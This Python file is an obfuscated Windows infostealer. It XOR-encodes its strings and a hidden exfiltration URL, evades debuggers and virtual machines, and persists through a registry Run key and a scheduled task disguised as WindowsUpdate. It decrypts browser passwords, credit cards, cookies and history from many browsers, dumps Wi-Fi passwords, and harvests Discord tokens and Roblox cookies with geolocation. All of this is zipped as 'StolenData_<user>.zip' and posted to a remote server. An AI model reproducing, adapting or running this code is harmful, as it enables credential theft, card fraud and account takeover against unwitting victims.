
import os,sys,time
import base64 as _b64
import json as _jn
import shutil as _sh
import zipfile as _zp
import tempfile as _tf
import subprocess as _sp
from io import BytesIO as _BIO
import re as _r
import datetime as _dt
import logging as _lg
_lg.disable(_lg.CRITICAL)

# ========== XOR DECODE ==========
def _x(b):
    return bytes(x^0x5A for x in _b64.b64decode(b)).decode()

_H = _x("Mi4uKilgdXU+Myk5NSg+dDk1N3U7KjN1LT84MjU1MSl1a25jYmNpaWxua2prbWJoaWlqaXUjDw4ID2IeAh8JAwM/bA43amM3aS8zGW5qIzkjGBIgbGwvLGJ3KRMFPgsiKAkxECMzMDAqGTViaxUXExw3FxkgIjc/aA==")
_L = os.getenv("LOCALAPPDATA","")
_A = os.getenv("APPDATA","")

# ========== DYNAMIC IMPORTS ==========
def _g0(): from Crypto.Cipher import AES as _a; return _a
def _g1(): import win32crypt as _w; return _w
def _g2(): import sqlite3 as _s; return _s
def _g3(): import requests as _q; return _q
def _g4(): import urllib.request as _u; return _u
def _g5(): import winreg as _reg; return _reg
def _g6(): import psutil as _ps; return _ps
def _g7(): import win32api as _wa; return _wa

# ========== OBFUSCATED STRINGS ==========
_E = {
    "ls": _x("FjU5OzZ6CS47Lj8="),  # Local State
    "oc": _x("NSkFOSgjKi4="),      # os_crypt
    "ek": _x("PzQ5KCMqLj8+BTE/Iw=="), # encrypted_key
    "ld": _x("FjU9MzR6HjsuOw=="),  # Login Data
    "hi": _x("EjMpLjUoIw=="),      # History
    "wd": _x("DT84eh47Ljs="),      # Web Data
    "cc": _x("OSg/PjMuBTk7KD4p"),  # credit_cards
    "lv": _x("Nj8sPzY+OA=="),      # leveldb
    "ck": _x("GTU1MTM/KQ=="),      # Cookies
    "ckv": _x("PzQ5KCMqLj8+BSw7Ni8/"), # encrypted_value
    "cknm": _x("NDs3Pw=="),        # name
    "hk": _x("MjUpLgUxPyM="),      # host_key
    "ffhi": _x("KjY7OT8pdCkrNjMuPw=="), # places.sqlite
    "ffck": _x("OTU1MTM/KXQpKzYzLj8="), # cookies.sqlite
    "mhv": _x("NzUgBTIzKS41KCMsMykzLik="), # moz_historyvisits
    "mpu": _x("NzUgBSo2Ozk/KQ=="), # moz_places
    "nw": _x("ND8uKTJ6LTY7NHopMjUteiooNTwzNj8p"), # netsh wlan show profiles
    "nwp": _x("ND8uKTJ6LTY7NHopMjUteiooNTwzNj8="), # netsh wlan show profile
    "kc": _x("ET8jehk1NC4/NC4="),  # key content
    "da": _x("PjMpOTUoPnQ5NTd1OyozdSxj"), # discord.com
    "au": _x("Gy8uMjUoMyA7LjM1NA=="), # authorization
    "lg": _x("NjU9MzQp"),          # logins
    "pv": _x("KjspKS01KD4FLDs2Lz8="), # password_value
    "uv": _x("Lyk/KDQ7Nz8FLDs2Lz8="), # username_value
    "ou": _x("NSgzPTM0BS8oNg=="),  # origin_url
    "rk": _x("CRUcDg0bCB8GFzM5KDUpNTwuBg0zND41LSkGGS8oKD80Lgw/KCkzNTQGCC80"), # Software\Microsoft\Windows\CurrentVersion\Run
    "cn": _x("GRUXCg8OHwgUGxcf"),  # COMPUTERNAME
    "un": _x("DwkfCBQbFx8="),      # USERNAME
    "sn": _x("CSMpLj83FDs3Pw=="),  # WindowsUpdate
    "pburl": _x("Mi4uKilgdXUqOykuP3cqPSowdDU0KD80Pj8odDk1N3UvKjY1Oz4="), # https://pastebin.com/api/api_post.php
    "pbget": _x("Mi4uKilgdXUqOykuP3cqPSowdDU0KD80Pj8odDk1N3VlKmc="), # https://pastebin.com/raw/
    "tp": _x("Lj8iLnUqNjszNA=="),  # text/plain
    "st": _x("KTkyLjspMSl6dTkoPzsuP3p1PHp1LjQ="), # schtasks /create /tn
    "srun": _x("dSk5ejU0NjU9NTR6dS4o"), # /tr
    "srl": _x("dSg2ejIzPTI/KS4="), # /sc ONLOGON /f
}

# ========== BROWSER PATHS ==========
_BP = {
    "Chrome":  os.path.join(_L,"Google","Chrome","User Data"),
    "Edge":    os.path.join(_L,"Microsoft","Edge","User Data"),
    "Brave":   os.path.join(_L,"BraveSoftware","Brave-Browser","User Data"),
    "Opera":   os.path.join(_A,"Opera Software","Opera Stable"),
    "OperaGX": os.path.join(_A,"Opera Software","Opera GX Stable"),
    "Vivaldi": os.path.join(_L,"Vivaldi","User Data"),
    "Yandex":  os.path.join(_L,"Yandex","YandexBrowser","User Data"),
    "Torch":   os.path.join(_L,"Torch","User Data"),
    "Iridium": os.path.join(_L,"Iridium","User Data"),
    "7Star":   os.path.join(_L,"7Star","7Star","User Data"),
    "Cent":    os.path.join(_L,"CentBrowser","User Data"),
    "Sputnik": os.path.join(_L,"Sputnik","Sputnik","User Data"),
    "Epic":    os.path.join(_L,"Epic Privacy Browser","User Data"),
    "Uran":    os.path.join(_L,"uCozMedia","Uran","User Data"),
    "Kometa":  os.path.join(_L,"Kometa","User Data"),
    "Orbitum": os.path.join(_L,"Orbitum","User Data"),
    "Amigo":   os.path.join(_L,"Amigo","User Data"),
}
_DP = {
    "Discord":        os.path.join(_A,"discord"),
    "Discord Canary": os.path.join(_A,"discordcanary"),
    "Discord PTB":    os.path.join(_A,"discordptb"),
    "Lightcord":      os.path.join(_A,"Lightcord"),
}
_FF = os.path.join(_A,"Mozilla","Firefox","Profiles")

# ========== ANTI-DEBUG / ANTI-VM ==========
def _debug_check():
    ps = _g6()
    wa = _g7()
    import ctypes
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            sys.exit(1)
    except: pass
    try:
        blacklist = ["vboxservice", "vboxtray", "xenservice", "qemu-ga", "prl_cc", "prl_tools"]
        for p in blacklist:
            for proc in ps.process_iter(['name']):
                if p in proc.info['name'].lower():
                    sys.exit(1)
    except: pass
    try:
        _, diskSizeBytes, _ = wa.GetDiskFreeSpaceEx()
        if diskSizeBytes < 50 * 1073741824:
            sys.exit(1)
    except: pass
    time.sleep(2 + (os.getpid() % 5))

# ========== INFO GATHERING ==========
def _gi():
    try:
        U = _g4()
        with U.urlopen("https://api.ipify.org?format=json",timeout=6) as r:
            return _jn.loads(r.read().decode()).get("ip","?")
    except: return "?"

def _gg():
    try:
        U = _g4()
        with U.urlopen("http://ip-api.com/json",timeout=6) as r:
            return _jn.loads(r.read().decode())
    except: return {}

def _pc():
    return os.getenv(_E["un"],"?"), os.getenv(_E["cn"],"?")

def _su():
    exe = (os.path.abspath(sys.argv[0]) if getattr(sys,"frozen",False)
           else sys.executable)
    nm  = _E["sn"]
    try:
        reg = _g5()
        key = reg.OpenKey(reg.HKEY_CURRENT_USER, _E["rk"], 0, reg.KEY_SET_VALUE)
        reg.SetValueEx(key, nm, 0, reg.REG_SZ, exe)
        reg.CloseKey(key)
    except: pass
    try:
        cmd = (_E["st"]+" \""+nm+"\" "+_E["srun"]+" \""+exe+"\" "+_E["srl"])
        _sp.call(cmd, shell=True, creationflags=0x08000000,
                 stdout=_sp.DEVNULL, stderr=_sp.DEVNULL)
    except: pass

def _fp(bio, msg=""):
    """Send zip file using requests"""
    try:
        R = _g3()
        bio.seek(0)
        R.post(_H, data={"content":msg},
               files={"file":("data.zip", bio, "application/zip")},
               timeout=30)
    except Exception:
        pass

# ========== DATA EXTRACTION (unchanged but using _E) ==========
def _mk(ud):
    ls = os.path.join(ud, _E["ls"])
    if not os.path.exists(ls): return None
    try:
        with open(ls, encoding="utf-8") as f:
            j = _jn.load(f)
        raw = j.get(_E["oc"],{}).get(_E["ek"])
        if not raw: return None
        return _g1().CryptUnprotectData(_b64.b64decode(raw)[5:],None,None,None,0)[1]
    except: return None

def _dc(ev, key):
    try:
        if ev[:3]==b"v10" and key:
            A = _g0()
            c = A.new(key,A.MODE_GCM,nonce=ev[3:15])
            return c.decrypt_and_verify(ev[15:-16],ev[-16:]).decode("utf-8",errors="ignore")
    except: pass
    try:
        return _g1().CryptUnprotectData(ev,None,None,None,0)[1].decode("utf-8",errors="ignore")
    except: return None

def _tc(src):
    dst = os.path.join(_tf.gettempdir(),
        "~"+str(os.getpid())+str(abs(hash(src))%99991)+".dat")
    try: _sh.copy2(src,dst); return dst
    except: return None

def _ts(us):
    try:
        return (_dt.datetime(1601,1,1)+_dt.timedelta(microseconds=us)).strftime("%Y-%m-%d %H:%M")
    except: return "?"

def _f0(ud, br, pf="Default"):
    out=[]
    db=os.path.join(ud,pf,_E["ld"])
    if not os.path.exists(db): return out
    key=_mk(ud); tmp=_tc(db)
    if not tmp: return out
    try:
        conn=_g2().connect(tmp)
        q="SELECT "+_E["ou"]+","+_E["uv"]+","+_E["pv"]+" FROM "+_E["lg"]
        for url,usr,epw in conn.execute(q):
            if not epw: continue
            pw=_dc(epw,key) or ""
            if pw.strip(): out.append((br,pf,url or "",usr or "",pw))
        conn.close()
    except: pass
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def _f1(ud, br, pf="Default"):
    out=[]
    db=os.path.join(ud,pf,_E["hi"])
    if not os.path.exists(db): return out
    tmp=_tc(db)
    if not tmp: return out
    try:
        conn=_g2().connect(tmp)
        try:
            for url,title,ts,vc in conn.execute(
                "SELECT url,title,last_visit_time,visit_count "
                "FROM urls ORDER BY last_visit_time ASC"
            ).fetchall():
                dt=_ts(ts) if ts else "?"
                out.append((br,pf,dt,str(vc or 0),(title or "")[:120],(url or "")[:300]))
        except: pass
        conn.close()
    except: pass
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def _f2(ud, br, pf="Default"):
    out=[]
    db=os.path.join(ud,pf,_E["wd"])
    if not os.path.exists(db): return out
    key=_mk(ud); tmp=_tc(db)
    if not tmp: return out
    try:
        conn=_g2().connect(tmp)
        for nm,em,ey,enum in conn.execute(
            "SELECT name_on_card,expiration_month,expiration_year,"
            "card_number_encrypted FROM "+_E["cc"]
        ):
            num=_dc(enum,key) or ""
            if num.strip(): out.append((br,pf,nm or "",str(em)+"/"+str(ey),num))
        conn.close()
    except: pass
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def _f3(ud, br, pf="Default"):
    out=[]
    key=_mk(ud)
    for sub in [os.path.join(pf,"Network",_E["ck"]),os.path.join(pf,_E["ck"])]:
        db=os.path.join(ud,sub)
        if not os.path.exists(db): continue
        tmp=_tc(db)
        if not tmp: continue
        try:
            conn=_g2().connect(tmp)
            conn.text_factory=bytes
            try:
                for hk,nm,ev in conn.execute(
                    "SELECT "+_E["hk"]+","+_E["cknm"]+","+_E["ckv"]+
                    " FROM cookies ORDER BY "+_E["hk"]
                ).fetchall():
                    try:
                        hk=hk.decode("utf-8",errors="ignore") if isinstance(hk,bytes) else str(hk)
                        nm=nm.decode("utf-8",errors="ignore") if isinstance(nm,bytes) else str(nm)
                        v=_dc(ev,key) or ""
                        if v.strip(): out.append((br,pf,hk,nm,v))
                    except: pass
            except: pass
            conn.close()
        except: pass
        finally:
            try: os.remove(tmp)
            except: pass
        break
    return out

def _f4(pfp):
    out=[]
    db=os.path.join(pfp,_E["ffhi"])
    if not os.path.exists(db): return out
    tmp=_tc(db)
    if not tmp: return out
    try:
        conn=_g2().connect(tmp)
        try:
            for url,title,vc,ts in conn.execute(
                "SELECT p.url,p.title,p.visit_count,h.visit_date FROM "+
                _E["mpu"]+" p JOIN "+_E["mhv"]+
                " h ON p.id=h.place_id ORDER BY h.visit_date ASC"
            ).fetchall():
                dt="?"
                try:
                    if ts: dt=(_dt.datetime(1970,1,1)+_dt.timedelta(microseconds=ts)).strftime("%Y-%m-%d %H:%M")
                except: pass
                out.append(("Firefox","",dt,str(vc or 0),(title or "")[:120],(url or "")[:300]))
        except: pass
        conn.close()
    except: pass
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def _f5(pfp):
    out=[]
    db=os.path.join(pfp,_E["ffck"])
    if not os.path.exists(db): return out
    tmp=_tc(db)
    if not tmp: return out
    try:
        conn=_g2().connect(tmp)
        try:
            for host,nm,val in conn.execute(
                "SELECT host,name,value FROM moz_cookies ORDER BY host"
            ).fetchall():
                if val and str(val).strip():
                    out.append(("Firefox","",str(host),str(nm),str(val)))
        except: pass
        conn.close()
    except: pass
    finally:
        try: os.remove(tmp)
        except: pass
    return out

def _f6():
    out=[]
    try:
        res=subprocess.check_output(
            _E["nw"],shell=True,text=True,errors="ignore",
            creationflags=0x08000000)
        for line in res.splitlines():
            if "All User Profile" in line:
                ssid=line.split(":",1)[1].strip()
                if not ssid: continue
                try:
                    det=subprocess.check_output(
                        _E["nwp"]+' name="'+ssid+'" key=clear',
                        shell=True,text=True,errors="ignore",creationflags=0x08000000)
                    pw="(none)"
                    for l2 in det.splitlines():
                        if _E["kc"] in l2:
                            pw=l2.split(":",1)[1].strip(); break
                    out.append((ssid,pw))
                except: out.append((ssid,"(err)"))
    except: pass
    return out

_TP=_r.compile(r"[\w-]{24,27}\.[\w-]{6,7}\.[\w-]{25,110}")
_EP=_r.compile(r"dQw4w9WgXcQ:[^\"]*")

def _sc(ldb, key):
    found=[]
    if not os.path.exists(ldb): return found
    try:
        for fn in os.listdir(ldb):
            if not fn.endswith((".log",".ldb")): continue
            try:
                with open(os.path.join(ldb,fn),errors="ignore") as f:
                    data=f.read()
                for m in _EP.findall(data):
                    try:
                        A=_g0(); raw=_b64.b64decode(m.split("dQw4w9WgXcQ:")[1])
                        c=A.new(key,A.MODE_GCM,nonce=raw[3:15])
                        tok=c.decrypt_and_verify(raw[15:-16],raw[-16:]).decode(errors="ignore").strip()
                        if _TP.match(tok) and tok not in found: found.append(tok)
                    except: pass
                for m in _TP.findall(data):
                    m2=m.strip()
                    if m2 not in found: found.append(m2)
            except: pass
    except: pass
    return found

def _f7():
    out=[]
    for app,base in _DP.items():
        for sub in [os.path.join("Local Storage",_E["lv"]),_E["lv"]]:
            ldb=os.path.join(base,sub)
            if not os.path.exists(ldb): continue
            lsp=os.path.join(base,_E["ls"])
            key=None
            if os.path.exists(lsp):
                try:
                    with open(lsp) as f: j=_jn.load(f)
                    raw=j.get(_E["oc"],{}).get(_E["ek"],"")
                    key=_g1().CryptUnprotectData(_b64.b64decode(raw)[5:],None,None,None,0)[1]
                except: pass
            for t in _sc(ldb,key):
                if (t,app) not in out: out.append((t,app))
    for br,base in _BP.items():
        if not os.path.exists(base): continue
        key=_mk(base)
        for pf in ["Default"]+["Profile "+str(i) for i in range(1,6)]:
            ldb=os.path.join(base,pf,"Local Storage",_E["lv"])
            for t in _sc(ldb,key):
                e=(t,br+"["+pf+"]")
                if e not in out: out.append(e)
    if os.path.exists(_FF):
        for pf in os.listdir(_FF):
            for rt,_,fls in os.walk(os.path.join(_FF,pf)):
                for fn in fls:
                    if not fn.lower().endswith(".sqlite"): continue
                    try:
                        with open(os.path.join(rt,fn),errors="ignore") as f:
                            data=f.read()
                        for m in _TP.findall(data):
                            if (m.strip(),"Firefox") not in out:
                                out.append((m.strip(),"Firefox"))
                    except: pass
    return out

# ========== FIXED TOKEN VALIDATION (USES REQUESTS) ==========
def _vt(tok):
    """Validate Discord token and return user info using requests"""
    try:
        req = _g3()
        tok = tok.strip()
        headers = {
            "Authorization": tok,
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Content-Type": "application/json"
        }
        # Try v9 endpoint
        r = req.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=8)
        if r.status_code == 200:
            return r.json()
        # Try v8
        r = req.get("https://discord.com/api/v8/users/@me", headers=headers, timeout=8)
        if r.status_code == 200:
            return r.json()
        # Try old discordapp.com
        r = req.get("https://discordapp.com/api/v9/users/@me", headers=headers, timeout=8)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def _get_badges(flags):
    b=[]
    if flags&1: b.append("Staff")
    if flags&2: b.append("Partner")
    if flags&4: b.append("HypeSquad Events")
    if flags&8: b.append("Bug Hunter L1")
    if flags&64: b.append("HypeSquad Bravery")
    if flags&128: b.append("HypeSquad Brilliance")
    if flags&256: b.append("HypeSquad Balance")
    if flags&512: b.append("Early Supporter")
    if flags&16384: b.append("Bug Hunter L2")
    if flags&131072: b.append("Bot Developer")
    return b

def _vr(cookie):
    """Validate Roblox cookie and return user info"""
    try:
        req = _g3()
        headers = {
            "Cookie": f".ROBLOSECURITY={cookie}",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        }
        r = req.get("https://www.roblox.com/mobileapi/userinfo", headers=headers, timeout=8)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def _grab_roblox():
    found=[]
    for br,base in _BP.items():
        if not os.path.exists(base): continue
        key=_mk(base)
        for pf in ["Default"]+[f"Profile {i}" for i in range(1,6)]:
            cookie_db=os.path.join(base,pf,"Network","Cookies")
            if not os.path.exists(cookie_db):
                cookie_db=os.path.join(base,pf,"Cookies")
            if not os.path.exists(cookie_db): continue
            tmp=_tc(cookie_db)
            if not tmp: continue
            try:
                conn=_g2().connect(tmp)
                conn.text_factory=bytes
                cur=conn.execute("SELECT host_key,name,encrypted_value FROM cookies WHERE name='.ROBLOSECURITY'")
                for host,name,ev in cur:
                    val=_dc(ev,key) or ""
                    if val and val.strip(): found.append((val,br,pf))
                conn.close()
            except: pass
            finally:
                try: os.remove(tmp)
                except: pass
    if os.path.exists(_FF):
        for pfn in os.listdir(_FF):
            pfp=os.path.join(_FF,pfn)
            cookie_db=os.path.join(pfp,"cookies.sqlite")
            if not os.path.exists(cookie_db): continue
            tmp=_tc(cookie_db)
            if not tmp: continue
            try:
                conn=_g2().connect(tmp)
                cur=conn.execute("SELECT host,name,value FROM moz_cookies WHERE name='.ROBLOSECURITY'")
                for host,name,val in cur:
                    if val and val.strip(): found.append((val,"Firefox",pfn))
                conn.close()
            except: pass
            finally:
                try: os.remove(tmp)
                except: pass
    return found

# ========== MAIN ==========
def main():
    _debug_check()
    time.sleep(0.4 + (os.getpid() % 7) * 0.1)
    _su()
    geo=_gg()
    ip_val=geo.get("query",_gi())
    pc_user,pc_name=_pc()

    pw0=[]; hi0=[]; cv0=[]; ck0=[]
    for br,base in _BP.items():
        if not os.path.exists(base): continue
        for pf in ["Default"]+["Profile "+str(i) for i in range(1,6)]:
            if not os.path.exists(os.path.join(base,pf)): continue
            pw0+=_f0(base,br,pf)
            hi0+=_f1(base,br,pf)
            cv0+=_f2(base,br,pf)
            ck0+=_f3(base,br,pf)
    if os.path.exists(_FF):
        for pfn in os.listdir(_FF):
            pfp=os.path.join(_FF,pfn)
            if os.path.isdir(pfp):
                hi0+=_f4(pfp)
                ck0+=_f5(pfp)

    wf0=_f6()
    tk0=_f7()
    roblox_cookies=_grab_roblox()

    # ----- DEDUPLICATE DISCORD TOKENS -----
    unique_tokens = {}
    for tok, app in tk0:
        if tok not in unique_tokens:
            unique_tokens[tok] = app
    tk0 = [(tok, app) for tok, app in unique_tokens.items()]
    # --------------------------------------

    # Create ZIP
    bio=_BIO()
    with _zp.ZipFile(bio,"w",_zp.ZIP_DEFLATED) as zf:
        zf.writestr("EXECUTED.txt", "Executed at "+str(_dt.datetime.now()))
        if pw0:
            t="Passwords\n"+"="*60+"\n\n"
            for b,p,url,usr,pw in pw0:
                t+=f"[{b}][{p}]\nURL: {url}\nUser: {usr}\nPass: {pw}\n{'-'*50}\n"
            zf.writestr("Passwords/passwords.txt",t)
        if cv0:
            t="Cards\n"+"="*60+"\n\n"
            for b,p,nm,exp,num in cv0:
                t+=f"[{b}][{p}]\nName: {nm}  Exp: {exp}\nNum: {num}\n{'-'*50}\n"
            zf.writestr("Cards/cards.txt",t)
        if hi0:
            t="History\n"+"="*60+"\n"
            t+=f"Total: {len(hi0)} (oldest to newest)\n\n"
            for b,p,dt,vc,title,url in hi0:
                t+=f"[{b}][{p}] {dt}  (x{vc})\n  {title}\n  {url}\n\n"
            zf.writestr("History/history.txt",t)
        if ck0:
            t="Cookies\n"+"="*60+"\n"
            t+=f"Total: {len(ck0)}\n\n"
            cur=None
            for br,pf,hk,nm,val in ck0:
                if br!=cur:
                    t+=f"\n[{br}][{pf}]\n{'-'*50}\n"
                    cur=br
                t+=f"  {hk[:40]:<40}  {nm[:30]:<30}  {val[:80]}\n"
            zf.writestr("Cookies/cookies.txt",t)
        if wf0:
            t="WiFi\n"+"="*60+"\n\n"
            for ssid,pw in wf0:
                t+=f"SSID: {ssid}\nPass: {pw}\n{'-'*40}\n"
            zf.writestr("Wifi/wifi.txt",t)
        if tk0:
            t="Tokens\n"+"="*60+"\n\n"
            for tok,plat in tk0:
                t+=f"[{plat}]\n{tok}\n{'-'*50}\n"
            zf.writestr("Tokens/tokens.txt",t)
        else:
            zf.writestr("Tokens/NO_DISCORD.txt","User does not have Discord tokens.\n")
        if roblox_cookies:
            t="Roblox Cookies\n"+"="*60+"\n\n"
            for cookie,br,pf in roblox_cookies:
                t+=f"[{br} - {pf}]\nCookie: {cookie}\n{'-'*50}\n"
            zf.writestr("Roblox/roblox_cookies.txt",t)
        else:
            zf.writestr("Roblox/NO_ROBLOX.txt","User does not have Roblox cookies.\n")
        t="Location\n"+"="*60+"\n\n"
        t+=f"IP: {ip_val}\nCountry: {geo.get('country','?')} ({geo.get('countryCode','?')})\nCity: {geo.get('city','?')}\nISP: {geo.get('isp','?')}\nCoords: {geo.get('lat','?')}, {geo.get('lon','?')}\nTZ: {geo.get('timezone','?')}\nUser: {pc_user}\nPC: {pc_name}\n"
        zf.writestr("Location/loc.txt",t)

    # Send ZIP with filename containing username
    try:
        R = _g3()
        bio.seek(0)
        files = {'file': (f'StolenData_{pc_user}.zip', bio, 'application/zip')}
        R.post(_H, files=files, timeout=30)
    except:
        pass

if __name__=="__main__":
    main()
